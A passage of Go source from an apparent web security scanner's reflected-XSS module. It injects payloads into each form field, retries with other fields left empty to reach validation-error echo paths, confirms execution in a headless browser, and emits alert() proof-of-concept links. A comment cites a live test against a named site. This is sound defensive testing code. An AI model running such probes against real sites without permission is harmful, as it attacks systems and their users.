	// the main loop) -- found live (2026-10-08, sipower.us): a classic
	// "sticky form" server (redisplays previously-entered values,
	// unescaped, ONLY on its own validation-error path) reflected a
	// real <script> payload in its Message field exactly as a manual
	// Burp test proved -- but ONLY when every OTHER required field
	// (Name/Email/Telephone/...) was left EMPTY, triggering that
	// error-redisplay code path. A fully realistic, validation-passing
	// submission (baselineRealistic, this package's own only strategy
	// before this fix) hits the SUCCESS path instead, which this exact
	// server never echoes the submitted value back on at all --
	// confirmed directly, side by side, against the real target:
	// identical payload, identical field, zero reflection with
	// baselineRealistic's bystander values, confirmed reflection with
	// baselineSparse's. Neither strategy subsumes the other (a
	// DIFFERENT real app might only reflect on its SUCCESS path, or
	// reject an incomplete submission before reaching either), so both
	// get tried -- baselineSparse only as a fallback when
	// baselineRealistic's own response didn't confirm anything, the
	// same "plain payload first, WAF-bypass variant only on failure"
	// shape this project's ssti/blindsqli packages already use.
	baselineRealistic := map[string]string{}
	baselineSparse := map[string]string{}
	for _, in := range form.Inputs {
		if in.Type == "submit" || in.Type == "button" || in.Type == "file" {
			continue
		}
		// A credential field (password, or a pre-filled email/username --
		// see htmlform.Input.IsCredentialField's own doc comment) never
		// becomes the injection target AND never gets a synthetic
		// bystander value either -- a page reached during the
		// authenticated crawl is routinely the logged-in account's own
		// edit-profile/change-password form, and inventing a value for
		// (or overwriting) its password/email/username field would
		// silently change the scan's own login credentials mid-scan.
		// Whatever the field already held (possibly empty) is what gets
		// submitted, unchanged -- in BOTH bystander strategies.
		if in.IsCredentialField() {
			baselineRealistic[in.Name] = in.Value
			baselineSparse[in.Name] = in.Value
			continue
		}
		// A type-aware synthesized value for every OTHER field so a
		// required email/number/select field alongside the one under
		// test doesn't make the whole submission get rejected by
		// validation before the payload's injection point is ever
		// reached -- the field actually under test is overwritten by
		// attempt[field] = payload immediately below regardless.
		baselineRealistic[in.Name] = in.SyntheticValue()
		// baselineSparse deliberately leaves every bystander field
		// EMPTY instead -- a hidden field (a CSRF token, an action
		// discriminator) is the one exception, kept at its real page
		// value in both strategies, since blanking it changes WHAT is
		// being submitted rather than how complete the submission is.
		if in.Type == "hidden" {
			baselineSparse[in.Name] = in.Value
		} else {
			baselineSparse[in.Name] = ""
		}
		if in.Type != "hidden" {
			testableFields = append(testableFields, in.Name)
		}
	}
	// See htmlform.Form.SubmitFieldValue's own doc comment: a form gated
	// behind a named submit button never runs its handler at all
	// without this.
	if name, value, ok := form.SubmitFieldValue(); ok {
		baselineRealistic[name] = value
		baselineSparse[name] = value
	}
	if len(testableFields) > maxFieldsPerForm {
		testableFields = testableFields[:maxFieldsPerForm]
	}

	var out []Finding
	for _, field := range testableFields {
		// See testPathSegments' identical "pending" variable for why:
		// don't stop trying variants at the first weak (non-exec-
		// confirmed) match -- a later, event-handler-bearing variant may
		// still find genuine execution proof for this same field.
		var pending *Finding
		for _, variant := range payloadVariants {
			if ctx.Err() != nil {
				if pending != nil {
					out = append(out, *pending)
					if onFinding != nil {
						onFinding(*pending)
					}
				}
				return out
			}
			marker := randomMarker()
			payload := variant.build(marker)

			var respBody, contentType, raw string
			var confirmedBaseline map[string]string
			for i, baseline := range [2]map[string]string{baselineRealistic, baselineSparse} {
				attempt := map[string]string{}
				for k, v := range baseline {
					attempt[k] = v
				}
				attempt[field] = payload

				if onAttempt != nil {
					if i == 0 {
						onAttempt("trying reflected-XSS payload (" + variant.name + ") in field " + field + " at " + actionURL)
					} else {
						onAttempt("no reflection in field " + field + " with every other field filled realistically -- retrying with every other field left empty (a validation-error redisplay path some apps only echo raw input on) at " + actionURL)
					}
				}

				data := url.Values{}
				for k, v := range attempt {
					data.Set(k, v)
				}
				var err error
				if method == http.MethodGet {
					respBody, contentType, raw, err = fetch(ctx, client, http.MethodGet, actionURL+"?"+data.Encode(), nil, "")
				} else {
					respBody, contentType, raw, err = fetch(ctx, client, method, actionURL, strings.NewReader(data.Encode()), "application/x-www-form-urlencoded")
				}
				if err != nil {
					continue
				}
				if variant.confirm(respBody, contentType, payload) {
					confirmedBaseline = baseline
					break
				}
			}
			if confirmedBaseline != nil {
				attempt := map[string]string{}
				for k, v := range confirmedBaseline {
					attempt[k] = v
				}
				attempt[field] = payload
				if onAttempt != nil {
					onAttempt("re-verifying reflected-XSS in field " + field + " with a real headless browser at " + actionURL)
				}
				var confirmedExec bool
				var screenshot []byte
				for _, execPayload := range variant.execPayload(payload, marker) {
					execAttempt := map[string]string{}
					for k, v := range attempt {
						execAttempt[k] = v
					}
					execAttempt[field] = execPayload
					if method == http.MethodGet {
						execData := url.Values{}
						for k, v := range execAttempt {
							execData.Set(k, v)
						}
						confirmedExec, screenshot = verifier.ConfirmGET(ctx, actionURL+"?"+execData.Encode(), marker)
					} else {
						confirmedExec, screenshot = verifier.ConfirmFormSubmit(ctx, actionURL, method, execAttempt, marker)
					}
					if confirmedExec {
						break
					}
				}
				if variant.requireExecProof && !confirmedExec {
					continue // static match too weak on its own for this variant -- see its own doc comment
				}
				severity, exploited := severityForExecution(confirmedExec)
				desc := fmt.Sprintf("Submitting %s=%s to %s returned that exact tag verbatim, unescaped, in the HTML "+
					"response (%s) -- the server reflects this field into the page without HTML-escaping it.%s",
					field, payload, actionURL, variant.name, executionNote(confirmedExec))
				if exploited {
					pocValue := humanAlertPayload(payload, marker)
					if method == http.MethodGet {
						pocVals := url.Values{}
						for k, v := range attempt {
							pocVals.Set(k, v)
						}
						pocVals.Set(field, pocValue)
						desc += " Manual PoC (paste into your own browser -- a real alert() popup confirms it): " + actionURL + "?" + pocVals.Encode()
					} else {
						desc += fmt.Sprintf(" Manual PoC (submit this form with %s set to %s -- a real alert() popup confirms it)", field, pocValue)
					}
				}

				f := Finding{
					Title:    reflectedTitle(confirmedExec, "field "+field),
					Severity: severity, Exploited: exploited,
					Description: desc,
					Evidence:    field + "=" + payload,
					URL:         actionURL, RawRequest: raw,
					Screenshot: screenshot,
				}
				if exploited {
					out = append(out, f)
					if onFinding != nil {
						onFinding(f)
					}
					pending = nil
					break
				}
				if pending == nil {
					pending = &f
				}
			}
		}
		if pending != nil {
			out = append(out, *pending)
			if onFinding != nil {
				onFinding(*pending)
			}
		}
	}
	return out
}
